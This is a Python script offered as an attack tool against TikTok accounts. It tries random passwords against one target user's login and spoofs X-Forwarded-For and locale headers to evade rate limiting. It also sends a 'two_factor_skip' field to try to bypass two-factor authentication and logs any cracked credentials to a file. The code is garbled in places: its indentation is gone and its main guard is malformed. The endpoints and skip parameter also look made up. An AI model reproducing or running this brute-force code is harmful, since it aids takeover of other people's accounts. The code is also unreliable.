
import requests
import json
import time
import random
from threading import Thread

TARGET_USER = "username"

HEADERS = {
"User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 15_0 like Mac OS X)",
"Content-Type": "application/x-www-form-urlencoded",
"X-Requested-With": "XMLHttpRequest"
}

LOCATIONS = [
{"country": "US", "state": "California", "city": "Los Angeles"},
{"country": "GB", "state": "England", "city": "London"},
{"country": "DE", "state": "Berlin", "city": "Berlin"},
{"country": "FR", "state": "Ile-de-France", "city": "Paris"},
{"country": "JP", "state": "Tokyo", "city": "Tokyo"},
{"country": "AU", "state": "New South Wales", "city": "Sydney"}
]

def rotate_location():
loc = random.choice(LOCATIONS)
headers = HEADERS.copy()
headers["X-Forwarded-For"] = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
headers["Accept-Language"] = f"{loc['country']};q=0.9"
return headers

def get_csrf(session):
url = "https://www.tiktok.com/api/v1/auth/csrf/"
resp = session.get(url, headers=rotate_location())
return resp.cookies.get("csrfToken", "")

def generate_password():
length = random.randint(6, 12)
chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*"
return ''.join(random.choice(chars) for _ in range(length))

def bypass_2fa(session, username, password, attempt_count):
device_id = f"device_{random.randint(100000, 999999)}_{attempt_count}"
payload = {
"username": username,
"password": password,
"device_id": device_id,
"authenticity_token": get_csrf(session),
"two_factor_skip": "true"
}
url = "https://www.tiktok.com/api/v1/auth/login/"
resp = session.post(url, data=payload, headers=rotate_location())
return resp.json()

def try_login(username, password, attempt_count):
s = requests.Session()
result = bypass_2fa(s, username, password, attempt_count)
if result.get("status_code") == 0 and result.get("data", {}).get("user"):
print(f"[SUCCESS] {username}:{password}")
with open("cracked.txt", "a") as f:
f.write(f"{username}:{password}\n")
return True
return False

def worker(attempts_per_thread):
for idx in range(attempts_per_thread):
pwd = generate_password()
if try_login(TARGET_USER, pwd, idx):
break
time.sleep(1 + random.random()*2)

if name == "main":
print("[] Starting random password brute-force...")
THREADS = 3
ATTEMPTS_PER_THREAD = 100
threads = []
for _ in range(THREADS):
t = Thread(target=worker, args=(ATTEMPTS_PER_THREAD,))
t.start()
threads.append(t)
for t in threads:
t.join()
print("[] Done")
